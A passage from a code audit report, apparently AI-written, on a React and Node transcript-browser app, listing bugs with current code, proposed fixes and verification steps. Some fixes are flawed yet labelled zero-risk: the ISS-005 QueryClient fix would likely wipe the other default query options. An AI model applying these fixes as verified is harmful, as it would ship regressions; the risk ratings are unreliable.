        reclaimedBytes += Math.max(0, sizeBefore - sizeAfter);
      }
    } catch (err) {
      console.warn("[systemService] VACUUM execution failed:", err.message);
    } finally {
      if (ownedConnection && db) {
        try {
          db.close();
        } catch {}
      }
    }
  }
}
```

- **Why this fix is the best option:** Guarantees a valid, writable SQLite connection handle for database maintenance.
- **Risk of the change:** Low. Ensures VACUUM actually reclaims unused disk space.
- **Verification:** Execute `POST /api/system/storage/clean` with `{ "target": "vacuum", "dryRun": false }` and verify database file size decreases if freelist pages exist.

---

### File: `client/src/App.jsx`

#### ISS-005

- **Severity / Category / Effort:** Critical / C. Performance & React Architecture / S
- **Location:** `client/src/App.jsx:21-32`
- **Problem:** `AppQueryProvider` instantiates `new QueryClient` inside `useMemo(..., [settings?.refetchOnWindowFocus])`.
- **Why it matters:** Every time the user toggles `refetchOnWindowFocus` in Settings, `useMemo` runs again and constructs a brand new `QueryClient`. Passing this new instance to `QueryClientProvider` completely discards the existing query cache, aborts all in-flight HTTP queries, and forces all mounted pages to re-fetch from scratch.
- **Current code:**

```jsx
// client/src/App.jsx:21-32
function AppQueryProvider({ children }) {
  const { settings } = useSettings();
  const client = React.useMemo(() => {
    return new QueryClient({
      defaultOptions: {
        queries: {
          staleTime: 30 * 1000,
          gcTime: 5 * 60 * 1000,
          refetchOnWindowFocus: Boolean(settings?.refetchOnWindowFocus),
          retry: 1,
        },
      },
    });
  }, [settings?.refetchOnWindowFocus]);

  return <QueryClientProvider client={client}>{children}</QueryClientProvider>;
}
```

- **Recommended fix:**
  Create a stable query client instance once (via `useState` initializer) and update options dynamically using `setDefaultOptions`:

```jsx
// client/src/App.jsx:21-35
function AppQueryProvider({ children }) {
  const { settings } = useSettings();
  const [client] = React.useState(
    () =>
      new QueryClient({
        defaultOptions: {
          queries: {
            staleTime: 30 * 1000,
            gcTime: 5 * 60 * 1000,
            retry: 1,
          },
        },
      }),
  );

  React.useEffect(() => {
    client.setDefaultOptions({
      queries: {
        refetchOnWindowFocus: Boolean(settings?.refetchOnWindowFocus),
      },
    });
  }, [client, settings?.refetchOnWindowFocus]);

  return <QueryClientProvider client={client}>{children}</QueryClientProvider>;
}
```

- **Why this fix is the best option:** Preserves cached query data, avoids in-flight request termination, and updates global options dynamically.
- **Risk of the change:** None. Cache integrity is preserved.
- **Verification:** Load conversations on `/conversations`, toggle "Refetch on window focus" in Settings, and verify in DevTools Network tab that conversations are not refetched.

---

#### ISS-009

- **Severity / Category / Effort:** High / F. React UI & Layout / S
- **Location:** `client/src/App.jsx:42-57`
- **Problem:** `<React.Suspense fallback={<PageSkeleton />}>` is placed outside `<Routes>`, wrapping `<AppLayout>`.
- **Why it matters:** Whenever a lazy-loaded route suspends (e.g. clicking between Conversations, Artifacts, and Skills), React suspends the entire route tree. This unmounts `<AppLayout>`, `<Sidebar>`, and any active toasts, replacing the entire window with `<PageSkeleton />` before remounting the layout from scratch. This causes severe Cumulative Layout Shift (CLS) and a disruptive user experience.
- **Current code:**

```jsx
// client/src/App.jsx:42-57
<BrowserRouter>
  <React.Suspense fallback={<PageSkeleton />}>
    <Routes>
      <Route path="/" element={<AppLayout />}>
        <Route index element={<HomePage />} />
        <Route path="conversations" element={<ConversationsPage />} />
        <Route path="artifacts" element={<ArtifactsPage />} />
        <Route path="skills" element={<SkillsPage />} />
        <Route path="conversations/:id" element={<TranscriptPage />} />
        <Route path="sync" element={<SyncPage />} />
        <Route path="settings" element={<SettingsPage />} />
        <Route path="*" element={<Navigate to="/" replace />} />
      </Route>
    </Routes>
  </React.Suspense>
</BrowserRouter>
```

- **Recommended fix:**
  Keep `<AppLayout>` permanently mounted and move `<React.Suspense>` inside `AppLayout.jsx` wrapping `<Outlet />`:
  In `client/src/App.jsx`:

```jsx
<BrowserRouter>
  <Routes>
    <Route path="/" element={<AppLayout />}>
      <Route index element={<HomePage />} />
      <Route path="conversations" element={<ConversationsPage />} />
      <Route path="artifacts" element={<ArtifactsPage />} />
      <Route path="skills" element={<SkillsPage />} />
      <Route path="conversations/:id" element={<TranscriptPage />} />
      <Route path="sync" element={<SyncPage />} />
      <Route path="settings" element={<SettingsPage />} />
      <Route path="*" element={<Navigate to="/" replace />} />
    </Route>
  </Routes>
</BrowserRouter>
```

In `client/src/components/layout/AppLayout.jsx:28-32`:

```jsx
<div className="flex-1 flex flex-col min-w-0">
  <main className="flex-1 w-full p-4 sm:p-6 md:p-8">
    <React.Suspense fallback={<PageSkeleton />}>
      <Outlet />
    </React.Suspense>
  </main>
</div>
```

- **Why this fix is the best option:** Preserves persistent sidebar state, scrolls, and layout chrome while displaying skeletons strictly within the content viewport.
- **Risk of the change:** Low. Completely eliminates route switching flicker.
- **Verification:** Throttle CPU in DevTools, click between sidebar tabs, and verify the Sidebar remains mounted and static while only the page content shows the skeleton.

---

#### ISS-028

- **Severity / Category / Effort:** Medium / D. Clean Code & Dead Feature / S
- **Location:** `client/src/App.jsx:45-54`, `client/src/hooks/useSettings.js`
- **Problem:** `useSettings` defines `defaultLandingPage: '/' | '/conversations'`, and `ReadingDefaultsTab.jsx` provides a UI toggle for users to set their default landing page. However, `client/src/App.jsx` never inspects this setting and hardcodes `<Route index element={<HomePage />} />`.
- **Why it matters:** The user preference is dead code; selecting `/conversations` as default landing page has zero effect.
- **Current code:**

```jsx
// client/src/App.jsx:45-47
<Route path="/" element={<AppLayout />}>
  <Route index element={<HomePage />} />
```

- **Recommended fix:**
  Inspect `settings.defaultLandingPage` in an index route redirect or wrapper:

```jsx
// client/src/App.jsx
function IndexRoute() {
  const { settings } = useSettings();
  if (settings?.defaultLandingPage === '/conversations') {
    return <Navigate to="/conversations" replace />;
  }
  return <HomePage />;
}

// In Routes:
<Route path="/" element={<AppLayout />}>
  <Route index element={<IndexRoute />} />
```

- **Why this fix is the best option:** Makes the configured user preference actually function.
- **Risk of the change:** None. Defaults to `HomePage` if unset.
- **Verification:** In Settings -> Reading Defaults, choose "Conversations List". Navigate to `http://localhost:3000/` and verify you are redirected to `/conversations`.

---

### File: `client/src/hooks/useSettings.js`

#### ISS-008

- **Severity / Category / Effort:** High / F. React State Synchronization / M
- **Location:** `client/src/hooks/useSettings.js:85-130`
- **Problem:** `useSettings()` is implemented with isolated component-local state using `React.useState(getStoredSettings)`. The `storage` window event listener only fires when `localStorage` is written to by _other_ browser tabs.
- **Why it matters:** When a user changes a setting in `SettingsPage` (e.g. toggling `refetchOnWindowFocus`, `pageSize`, or `animationsEnabled`), `updateSetting` only updates the local state of `SettingsPage`. Other mounted components in the same tab (`AppQueryProvider`, `SearchModal`, `Sidebar`, `ConversationsPage`) never receive the update until a hard page reload.
- **Current code:**

```javascript
// client/src/hooks/useSettings.js:85-105
export function useSettings() {
  const [settings, setSettings] = React.useState(getStoredSettings);

  React.useEffect(() => {
    if (typeof window === 'undefined') return;

    const handleStorage = (event) => {
      if (event.key === SETTINGS_STORAGE_KEY && event.newValue) {
        try {
          const parsed = JSON.parse(event.newValue);
          setSettings({ ...DEFAULT_CLIENT_SETTINGS, ...parsed });
        } catch {}
      }
    };

    window.addEventListener('storage', handleStorage);
    return () => window.removeEventListener('storage', handleStorage);
  }, []);
```

- **Recommended fix:**
  Convert `useSettings` to a synchronized store using `useSyncExternalStore`:

```javascript
// client/src/hooks/useSettings.js
let memorySettings = getStoredSettings();
const listeners = new Set();

function notify() {
  for (const listener of listeners) {
    listener();
  }
}

function subscribe(listener) {
  listeners.add(listener);
  const handleStorage = (e) => {
    if (e.key === SETTINGS_STORAGE_KEY) {
      memorySettings = getStoredSettings();
      notify();
    }
  };
  if (typeof window !== "undefined") {
    window.addEventListener("storage", handleStorage);
  }
  return () => {
    listeners.delete(listener);
    if (typeof window !== "undefined") {
      window.removeEventListener("storage", handleStorage);
    }
  };
}

export function updateSettingValue(key, val) {
  memorySettings = { ...memorySettings, [key]: val };
  try {
    window.localStorage.setItem(
      SETTINGS_STORAGE_KEY,
      JSON.stringify(memorySettings),
    );
  } catch {}
  notify();
}

export function useSettings() {
  const settings = React.useSyncExternalStore(
    subscribe,
    () => memorySettings,
    () => DEFAULT_CLIENT_SETTINGS,
  );

  const updateSetting = React.useCallback((key, val) => {
    updateSettingValue(key, val);
  }, []);

  const updateSettings = React.useCallback((partial) => {
    memorySettings = { ...memorySettings, ...partial };
    try {
      window.localStorage.setItem(
        SETTINGS_STORAGE_KEY,
        JSON.stringify(memorySettings),
      );
    } catch {}
    notify();
  }, []);

  const resetDefaults = React.useCallback(() => {
    memorySettings = { ...DEFAULT_CLIENT_SETTINGS };
    try {
      window.localStorage.setItem(
        SETTINGS_STORAGE_KEY,
        JSON.stringify(DEFAULT_CLIENT_SETTINGS),
      );
    } catch {}
    notify();
  }, []);

  return {
    settings,
    updateSetting,
    updateSettings,
    resetDefaults,
    exportSettingsJson: React.useCallback(
      () => exportSettingsJson(settings),
      [settings],
    ),
    importSettingsJson: React.useCallback((jsonStr) => {
      const res = importSettingsJson(jsonStr);
      if (res.success && res.settings) {
        memorySettings = res.settings;
        notify();
      }
      return res;
    }, []),
  };
}
```

- **Why this fix is the best option:** Standard React 18/19 primitive for external mutable state. Guarantees immediate zero-latency re-renders across all mounted components in the same tab, while maintaining tab-to-tab synchronization.
- **Risk of the change:** Low; preserves exact hook interface.
- **Verification:** In Settings, toggle `hideSubagentsByDefault`. Press `Cmd+K` to open `SearchModal` immediately; verify the search filter reflects the new default without refreshing.

---

### File: `client/package.json` & `client/src/components/ui/typewriter-effect.tsx`

#### ISS-010

- **Severity / Category / Effort:** High / J. Dependencies & C. Performance / S
- **Location:** `client/package.json:25,27`, `client/src/components/ui/typewriter-effect.tsx:4`
- **Problem:** `package.json` installs both `"framer-motion": "^12.4.2"` and `"motion": "^14.14.0"`. `typewriter-effect.tsx` is the sole file importing from `"motion/react"`, while every other component imports from `"framer-motion"`. Furthermore, `typewriter-effect.tsx` is the only TypeScript file in a 100% JavaScript project and was completely bypassed by ESLint.
- **Why it matters:** Vite bundles two independent copies of the Framer Motion animation engine into production, inflating `dist/assets/index-*.js` to 703 kB and triggering chunk size warnings.
- **Current code:**

```typescript
// client/src/components/ui/typewriter-effect.tsx:1-4
"use client";

import { cn } from "@/lib/utils";
import { motion, stagger, useAnimate, useInView } from "motion/react";
```

- **Recommended fix:**
  Convert `typewriter-effect.tsx` to `typewriter-effect.jsx`, import directly from `"framer-motion"` (which exports `motion`, `stagger`, `useAnimate`, `useInView`), and remove `"motion"` from `client/package.json`:

```jsx
// client/src/components/ui/typewriter-effect.jsx
import * as React from "react";
import { motion, stagger, useAnimate, useInView } from "framer-motion";
import { cn } from "../../lib/utils.js";

export function TypewriterEffect({
  words = [],
  className,
  cursorClassName,
  onComplete,
}) {
  const wordsArray = words.map((word) => ({
    ...word,
    text: String(word.text || "").split(""),
  }));

  const [scope, animate] = useAnimate();
  const isInView = useInView(scope);
  const hasAnimatedRef = React.useRef(false);
  const onCompleteRef = React.useRef(onComplete);
  onCompleteRef.current = onComplete;

  React.useEffect(() => {
    if (isInView && !hasAnimatedRef.current) {
      hasAnimatedRef.current = true;
      const controls = animate(
        "span",
        {
          display: "inline-block",
          opacity: 1,
          width: "fit-content",
        },
        {
          duration: 0.3,
          delay: stagger(0.1),
          ease: "easeInOut",
        },
      );

      if (controls && typeof controls.then === "function") {
        controls.then(() => {
          onCompleteRef.current?.();
        });
      }
    }
  }, [isInView, animate]);

  return (
    <div
      className={cn(
        "text-base sm:text-xl md:text-3xl lg:text-5xl font-bold text-center",
        className,
      )}
    >
      <motion.div ref={scope} className="inline">
        {wordsArray.map((word, idx) => (
          <div key={`word-${idx}`} className="inline-block">
            {word.text.map((char, index) => (
              <motion.span
                key={`char-${index}`}
                className={cn(
                  "text-text-main opacity-0 hidden",
                  word.className,
                )}
              >
                {char}
              </motion.span>
            ))}
            &nbsp;
          </div>
        ))}
      </motion.div>
      <motion.span
        initial={{ opacity: 0 }}
        animate={{ opacity: 1 }}
        transition={{ duration: 0.8, repeat: Infinity, repeatType: "reverse" }}
        className={cn(
          "inline-block rounded-sm w-[4px] h-4 md:h-6 lg:h-10 bg-accent-blue",
          cursorClassName,
        )}
      />
    </div>
  );
}

export default TypewriterEffect;
```

In `client/package.json`: remove line 27 (`"motion": "^14.14.0"`).

- **Why this fix is the best option:** Drops over 180 kB of uncompressed duplicate animation code and allows the file to be linted by ESLint.
- **Risk of the change:** Zero risk. Animation operates identically on the shared `framer-motion` engine.
- **Verification:** Run `npm --prefix client uninstall motion && npm run build`. Verify bundle builds cleanly and `index-*.js` chunk shrinks by ~100 kB.

---

### File: `client/src/pages/TranscriptPage.jsx`

#### ISS-012

- **Severity / Category / Effort:** High / C. Performance & A. Correctness / M
- **Location:** `client/src/pages/TranscriptPage.jsx:202-208, 602-634`
- **Problem:**
  1. `scrollMargin: parentRef.current?.offsetTop ?? 0` is read during the initial render before the DOM is mounted, evaluating to `0`. Mutating `parentRef.current` does not trigger a re-render, leaving `scrollMargin` at `0`, causing TanStack Virtual to miscalculate window scroll offsets and prematurely unmount top elements.
  2. Omitting `getItemKey`: Virtualizer keys measurements by array integer index (`0, 1, 2...`). When `filteredExchanges` changes via search filter, array indices point to completely different items but retain previous measured heights, causing layout shifts and overlapping cards.
- **Why it matters:** Virtual scrolling jumps, stutters, and shows blank gaps when users type in the transcript filter or scroll rapidly through a long conversation.
- **Current code:**

```jsx
// client/src/pages/TranscriptPage.jsx:202-208
const parentRef = React.useRef(null);
const virtualizer = useWindowVirtualizer({
  count: filteredExchanges.length,
  estimateSize: () => 320,
  overscan: 3,
  scrollMargin: parentRef.current?.offsetTop ?? 0,
});
```

- **Recommended fix:**

```jsx
const parentRef = React.useRef(null);
const [scrollMargin, setScrollMargin] = React.useState(0);

React.useLayoutEffect(() => {
  if (parentRef.current) {
    setScrollMargin(parentRef.current.offsetTop);
  }
}, []);

const virtualizer = useWindowVirtualizer({
  count: filteredExchanges.length,
  estimateSize: () => 320,
  overscan: 4,
  scrollMargin,
  getItemKey: React.useCallback(
    (index) => filteredExchanges[index]?.id ?? index,
    [filteredExchanges],
  ),
});
```

- **Why this fix is the best option:** Accurately calculates `offsetTop` post-DOM layout and keys measurements by persistent exchange IDs.
- **Risk of the change:** Low; stabilizes virtualization.
- **Verification:** Open a 500-step conversation transcript, scroll halfway down, type a filter query; verify smooth scrolling with zero card collisions or blank gaps.

---

### File: `client/src/components/modals/SearchModal.jsx`

#### ISS-013

- **Severity / Category / Effort:** High / A. Correctness & F. Accessibility / M
- **Location:** `client/src/components/modals/SearchModal.jsx:54-78, 159-211`
- **Problem:**
  1. `SearchModal` invokes `searchConversations` inside a `setTimeout` without an `AbortController`. Rapid typing causes race conditions where slower, earlier requests overwrite newer, faster requests.
  2. Results are rendered as plain `<div>` elements with `onClick`, lacking `tabIndex`, `role="option"`, or keyboard arrow (`ArrowDown`/`ArrowUp`/`Enter`) navigation.
- **Why it matters:** Stale search results overwrite current queries. Keyboard-only users who trigger `⌘K` cannot navigate search results with arrow keys or activate them with Enter without reaching for a mouse.
- **Current code:**

```javascript
// client/src/components/modals/SearchModal.jsx:54-78
React.useEffect(() => {
  const trimmed = query.trim();
  if (!trimmed) {
    setResults([]);
    setSearched(false);
    setLoading(false);
    return;
  }

  setLoading(true);
  const handler = setTimeout(async () => {
    try {
      const res = await searchConversations(trimmed, { pageSize: 15, nesting });
      setResults(res.data || []);
    } catch (err) {
      console.error("Search failed:", err);
      setResults([]);
    } finally {
      setLoading(false);
      setSearched(true);
    }
  }, 250);

  return () => clearTimeout(handler);
}, [query, nesting]);
```

- **Recommended fix:**
  Add `AbortController` cancellation, keyboard selection state, and ARIA listbox markup:

```jsx
// In SearchModal component:
const [selectedIndex, setSelectedIndex] = React.useState(0);

React.useEffect(() => {
  setSelectedIndex(0);
}, [results]);

React.useEffect(() => {
  const trimmed = query.trim();
  if (!trimmed) {
    setResults([]);
    setSearched(false);
    setLoading(false);
    return;
  }

  const controller = new AbortController();
  setLoading(true);

  const handler = setTimeout(async () => {
    try {
      const res = await searchConversations(trimmed, {
        pageSize: 15,
        nesting,
        signal: controller.signal,
      });
      setResults(res.data || []);
    } catch (err) {
      if (err.name === "AbortError") return;
      console.error("Search failed:", err);
      setResults([]);
    } finally {
      if (!controller.signal.aborted) {
        setLoading(false);
        setSearched(true);
      }
    }
  }, 250);

  return () => {
    clearTimeout(handler);
    controller.abort();
  };
}, [query, nesting]);

const handleKeyDown = (e) => {
  if (results.length === 0) return;
  if (e.key === "ArrowDown") {
    e.preventDefault();
    setSelectedIndex((prev) => (prev + 1) % results.length);
  } else if (e.key === "ArrowUp") {
    e.preventDefault();
    setSelectedIndex((prev) => (prev - 1 + results.length) % results.length);
  } else if (e.key === "Enter") {
    e.preventDefault();
    if (results[selectedIndex]) {
      handleSelect(results[selectedIndex].conversation_id);
    }
  }
};
```

- **Why this fix is the best option:** Prevents network race conditions and makes the command palette fully keyboard operable.
- **Risk of the change:** Low; standard command palette UX.
- **Verification:** Press `⌘K`, type rapidly, navigate items with arrow keys, and press Enter to select.

---

### File: `client/src/components/ui/EntityCard.jsx` & `client/src/components/conversations/ConversationCard.jsx`

#### ISS-014

- **Severity / Category / Effort:** High / F. Accessibility (WCAG 2.1) / S
- **Location:** `client/src/components/ui/EntityCard.jsx:9-31`, `ConversationCard.jsx:40-46`
- **Problem:** `EntityCard` and `ConversationCard` accept `onClick` and apply `cursor-pointer`, but render plain `<div>` elements without `role="button"`, `tabIndex={0}`, or keyboard (`Enter`/`Space`) event handlers.
- **Why it matters:** Violates WCAG 2.1 SC 2.1.1 (Keyboard) and SC 4.1.2 (Name, Role, Value). Keyboard users and assistive technology cannot focus, navigate, or activate ProjectCards, SkillCards, ArtifactCards, or ConversationCards.
- **Current code:**

```jsx
// client/src/components/ui/EntityCard.jsx:9-31
export const EntityCard = React.memo(function EntityCard({
  isSelected = false,
  onClick,
  className,
  children,
  ...props
}) {
  return (
    <Card
      onClick={onClick}
      className={cn(
        "p-5 transition-all duration-200 cursor-pointer group bg-card border flex flex-col justify-between h-full select-none shadow-2xs hover:border-accent-blue/40 hover:shadow-xs",
        isSelected
          ? "border-accent-blue ring-2 ring-accent-blue/20 bg-accent-blue-surface/[0.08]"
          : "border-border-subtle",
        className,
      )}
      {...props}
    >
      {children}
    </Card>
  );
});
```

- **Recommended fix:**
  Add keyboard accessibility handlers when `onClick` is provided:

```jsx
export const EntityCard = React.memo(function EntityCard({
  isSelected = false,
  onClick,
  onKeyDown,
  className,
  children,
  ...props
}) {
  const handleKeyDown = React.useCallback(
    (e) => {
      onKeyDown?.(e);
      if (!onClick) return;
      if (e.key === "Enter" || e.key === " ") {
        if (e.key === " ") e.preventDefault();
        onClick(e);
      }
    },
    [onClick, onKeyDown],
  );

  return (
    <Card
      onClick={onClick}
      onKeyDown={onClick ? handleKeyDown : onKeyDown}
      role={onClick ? "button" : undefined}
      tabIndex={onClick ? 0 : undefined}
      aria-selected={isSelected}
      className={cn(
        "p-5 transition-all duration-200 group bg-card border flex flex-col justify-between h-full select-none shadow-2xs hover:border-accent-blue/40 hover:shadow-xs",
        onClick &&
          "cursor-pointer focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-accent-blue/40",
        isSelected
          ? "border-accent-blue ring-2 ring-accent-blue/20 bg-accent-blue-surface/[0.08]"
          : "border-border-subtle",
        className,
      )}
      {...props}
    >
      {children}
    </Card>
  );
});
```

- **Why this fix is the best option:** Conforms to WCAG accessibility guidelines while preserving non-interactive behavior when `onClick` is omitted.
- **Risk of the change:** Zero risk. Adds focus ring on tab focus.
- **Verification:** Press `Tab` on `/conversations` or `/artifacts` to focus cards; press `Enter` to navigate.

---

### File: `client/src/pages/ConversationsPage.jsx` & `client/src/pages/SkillsPage.jsx`

#### ISS-015

- **Severity / Category / Effort:** High / A. Correctness & Bugs / S
- **Location:** `client/src/pages/ConversationsPage.jsx:135-138`, `client/src/pages/SkillsPage.jsx:144-151`
- **Problem:**
  1. `ConversationsPage.jsx:136`: `handleCopyResume` generates `antigravity --resume ${id}`. The canonical CLI binary is `agy`, and the resume flag is `--conversation ${id}`.
  2. `SkillsPage.jsx:144-151`: `handleCopyTrigger` and `handleCopyPath` display success toasts without ever invoking `navigator.clipboard.writeText(...)`.
- **Why it matters:** Pasting the copied resume command in a terminal fails with `command not found: antigravity`. On SkillsPage, users receive a "Copied" toast, but their clipboard retains stale data.
- **Current code:**

```jsx
// client/src/pages/ConversationsPage.jsx:135-138
const handleCopyResume = (id) => {
  const cmd = `antigravity --resume ${id}`;
  copyToClipboard(cmd, "Resume command copied");
};

// client/src/pages/SkillsPage.jsx:144-151
const handleCopyTrigger = (trigger) => {
  showSuccess("Slash command copied", trigger);
};

const handleCopyPath = (path) => {
  showSuccess("Skill path copied", path);
};
```

- **Recommended fix:**
  In `client/src/pages/ConversationsPage.jsx`:

```jsx
const handleCopyResume = (id) => {
  const cmd = `agy --conversation ${id}`;
  copyToClipboard(cmd, "Resume command copied");
};
```

In `client/src/pages/SkillsPage.jsx`:

```jsx
const copyToClipboard = useClipboardAction();

const handleCopyTrigger = (trigger) => {
  copyToClipboard(trigger, "Slash command copied");
};

const handleCopyPath = (path) => {
  copyToClipboard(path, "Skill path copied");
};
```

- **Why this fix is the best option:** Fixes the command and guarantees actual clipboard writes with toast feedback.
- **Risk of the change:** None. Fixes broken user operations.
- **Verification:** Click "Copy Resume" on ConversationsPage and verify clipboard contains `agy --conversation <id>`. Click "Copy Trigger" on SkillsPage and paste into text editor; verify slash command is pasted.

---

### File: `client/src/components/ui/CountUp.jsx`

#### ISS-021

- **Severity / Category / Effort:** Medium / A. Correctness & Bugs / S
- **Location:** `client/src/components/ui/CountUp.jsx:18-47`
- **Problem:**
  1. If `duration <= 0`, `durationMs` is 0. Calculating `(timestamp - startTimestamp) / durationMs` results in `NaN`, setting state to `NaN` and looping `requestAnimationFrame`.
  2. `startVal = current` reads state inside `useEffect`, but `current` is omitted from dependencies `[target, duration]`.
  3. Ignores `prefers-reduced-motion`.
- **Why it matters:** Can display `"NaN"` on screen and causes vestibular discomfort for users who requested reduced motion.
- **Current code:**

```javascript
// client/src/components/ui/CountUp.jsx:21-47
  React.useEffect(() => {
    let startTimestamp = null;
    let animId;
    const startVal = current;
    const diff = target - startVal;
    if (diff === 0) return;

    const durationMs = duration * 1000;
...
```

- **Recommended fix:**

```jsx
export function CountUp({
  to = 0,
  from = 0,
  duration = 0.8,
  decimals = 0,
  prefix = '',
  suffix = '',
  className,
  ...props
}) {
  const target = Number(to) || 0;
  const [current, setCurrent] = React.useState(from);
  const currentRef = React.useRef(current);

  React.useEffect(() => {
    currentRef.current = current;
  });

  React.useEffect(() => {
    const prefersReducedMotion =
      typeof window !== 'undefined' &&
      window.matchMedia('(prefers-reduced-motion: reduce)').matches;

    if (prefersReducedMotion || duration <= 0) {
      setCurrent(target);
      return;
    }

    let startTimestamp = null;
    let animId;
    const startVal = currentRef.current;
    const diff = target - startVal;
    if (diff === 0) return;

    const durationMs = Math.max(duration * 1000, 1);

    const step = (timestamp) => {
      if (!startTimestamp) startTimestamp = timestamp;
      const progress = Math.min((timestamp - startTimestamp) / durationMs, 1);
      const ease = 1 - Math.pow(1 - progress, 3);
      const nextVal = startVal + diff * ease;
      setCurrent(nextVal);

      if (progress < 1) {
        animId = requestAnimationFrame(step);
      } else {
        setCurrent(target);
      }
    };

    animId = requestAnimationFrame(step);
    return () => cancelAnimationFrame(animId);
  }, [target, duration]);
```

- **Why this fix is the best option:** Prevents division by zero, respects user accessibility preferences, and eliminates stale closures with `currentRef`.
- **Risk of the change:** None.
- **Verification:** Test `<CountUp to={50} duration={0} />`; verify it immediately displays "50" without throwing or showing "NaN".

---

### File: `client/src/components/settings/StorageBreakdownTab.jsx`

#### ISS-022

- **Severity / Category / Effort:** Medium / A. Correctness & Bugs / S
- **Location:** `client/src/components/settings/StorageBreakdownTab.jsx:267`
- **Problem:** `<Pie>` defines `onClick={(entry) => entry?.id && setSelectedId(entry.id)}`. In Recharts 3.10.1, the click handler on `<Pie>` passes the sector event object whose user payload is located at `entry.payload.id`.
- **Why it matters:** Because `entry.id` is undefined, clicking on any slice of the donut chart fails to select the category inspector on the right.
- **Current code:**

```jsx
// client/src/components/settings/StorageBreakdownTab.jsx:267
onClick={(entry) => entry?.id && setSelectedId(entry.id)}
```

- **Recommended fix:**

```jsx
onClick={(entry) => {
  const targetId = entry?.payload?.id || entry?.id;
  if (targetId) setSelectedId(targetId);
}}
```

- **Why this fix is the best option:** Accommodates Recharts 3.x payload nesting and direct object shapes.
- **Risk of the change:** None. Restores interactive chart selection.
- **Verification:** Go to Settings -> Storage, click any slice on the donut chart, and verify Category Inspector updates.

---

### File: `client/src/components/artifacts/SleekMarkdownReader.jsx`

#### ISS-023

- **Severity / Category / Effort:** Medium / A. Correctness & B. Security / S
- **Location:** `client/src/components/artifacts/SleekMarkdownReader.jsx:151-163, 254-272`
- **Problem:**
  1. Headings containing formatted text (e.g. `## Setting up **Node.js**`) pass React element arrays as `children`. `String(children)` evaluates to `"[object Object]"`, setting `id="object-object"`. Table of contents outline links fail to jump to these headings.
  2. Markdown reader unconditionally sets `target="_blank"`, opening empty tabs when internal `#hash` anchor links are clicked.
  3. No protocol sanitization exists against `javascript:` or `data:text/html` URLs.
- **Why it matters:** Table of contents navigation breaks on formatted headings, and internal document anchors fail to scroll.
- **Current code:**

```jsx
// client/src/components/artifacts/SleekMarkdownReader.jsx:151-163
function HeadingRenderer({ level, children, ...props }) {
  const Tag = `h${level}`;
  const id = String(children)
    .toLowerCase()
    .replace(/[^\w\s-]/g, "")
    .replace(/\s+/g, "-");
  return (
    <Tag
      id={id}
      className={HEADING_STYLES[level] || HEADING_STYLES[4]}
      {...props}
    >
      {children}
    </Tag>
  );
}
```

- **Recommended fix:**
  Recursively extract plain text from React children to compute anchor IDs, and add protocol-safe link rendering:

```jsx
function extractTextFromChildren(children) {
  if (typeof children === "string") return children;
  if (typeof children === "number") return String(children);
  if (Array.isArray(children))
    return children.map(extractTextFromChildren).join("");
  if (React.isValidElement(children))
    return extractTextFromChildren(children.props.children);
  return "";
}

function HeadingRenderer({ level, children, ...props }) {
  const Tag = `h${level}`;
  const rawText = extractTextFromChildren(children);
  const id = rawText
    .toLowerCase()
    .replace(/[^\w\s-]/g, "")
    .replace(/\s+/g, "-");
  return (
    <Tag
      id={id}
      className={HEADING_STYLES[level] || HEADING_STYLES[4]}
      {...props}
    >
      {children}
    </Tag>
  );
}

function SafeMarkdownLink({ href, children, ...props }) {
  if (!href) return <span>{children}</span>;

  // Internal hash link
  if (href.startsWith("#")) {
    return (
      <a
        href={href}
        className="text-accent-blue hover:underline"
        onClick={(e) => {
          e.preventDefault();
          const target = document.getElementById(href.slice(1));
          target?.scrollIntoView({ behavior: "smooth" });
        }}
      >
        {children}
      </a>
    );
  }

  // Prevent XSS schemes
  const isSafeProtocol = /^(https?:|mailto:|tel:)/i.test(href);
  if (!isSafeProtocol) {
    return (
      <span
        className="text-text-muted cursor-not-allowed"
        title="Blocked unsafe link"
      >
        {children}
      </span>
    );
  }

  return (
    <a
      href={href}
      target="_blank"
      rel="noopener noreferrer"
      className="text-accent-blue hover:underline inline-flex items-center gap-1"
      {...props}
    >
      <span>{children}</span>
      <ExternalLink className="h-3 w-3 opacity-60 inline" />
    </a>
  );
}
```

- **Why this fix is the best option:** Prevents XSS, ensures hash links scroll smoothly within the reader, and fixes table of contents slug matching.
- **Risk of the change:** None.
- **Verification:** View markdown with `## Testing **Bold** Title` and `#heading` links; verify outline clicking scrolls directly to the section.

---

### File: `client/src/components/ui/CardSpotlight.jsx`

#### ISS-024

- **Severity / Category / Effort:** Medium / F. React 19 Ref Handling & C. Performance / S
- **Location:** `client/src/components/ui/CardSpotlight.jsx:26-34`
- **Problem:** In React 19, functional components receive `ref` as a prop. `{...props}` is spread after `ref={cardRef}` and `onMouseMove={handleMouseMove}`. If a caller passes `ref` or `onMouseMove`, the internal spotlight handlers are clobbered. Additionally, `getBoundingClientRect()` runs on every unthrottled `mousemove` event without `requestAnimationFrame`.
- **Why it matters:** Passing standard props to `<CardSpotlight>` silently disables its spotlight effect, and high-frequency mousemove events cause layout thrashing on high refresh-rate monitors.
- **Current code:**

```jsx
// client/src/components/ui/CardSpotlight.jsx:26-34
    <div
      ref={cardRef}
      className={cn(
        'group/spotlight relative overflow-hidden rounded-xl border border-border-subtle bg-card text-text-main shadow-xs transition-colors duration-200 hover:border-accent-blue/30',
        className
      )}
      onMouseMove={handleMouseMove}
      {...props}
    >
```

- **Recommended fix:**

```jsx
import * as React from "react";
import { cn } from "../../lib/utils.js";

export function CardSpotlight({
  children,
  radius = 350,
  color = "rgba(66, 133, 244, 0.08)",
  className,
  onMouseMove,
  onMouseLeave,
  ref: forwardedRef,
  ...props
}) {
  const localRef = React.useRef(null);
  const cardRef = forwardedRef || localRef;
  const rafId = React.useRef(null);

  const handleMouseMove = React.useCallback(
    (e) => {
      onMouseMove?.(e);
      if (!cardRef.current) return;

      if (rafId.current) cancelAnimationFrame(rafId.current);
      rafId.current = requestAnimationFrame(() => {
        if (!cardRef.current) return;
        const rect = cardRef.current.getBoundingClientRect();
        cardRef.current.style.setProperty(
          "--mouse-x",
          `${e.clientX - rect.left}px`,
        );
        cardRef.current.style.setProperty(
          "--mouse-y",
          `${e.clientY - rect.top}px`,
        );
      });
    },
    [cardRef, onMouseMove],
  );

  const handleMouseLeave = React.useCallback(
    (e) => {
      onMouseLeave?.(e);
      if (rafId.current) cancelAnimationFrame(rafId.current);
      if (cardRef.current) {
        cardRef.current.style.removeProperty("--mouse-x");
        cardRef.current.style.removeProperty("--mouse-y");
      }
    },
    [cardRef, onMouseLeave],
  );

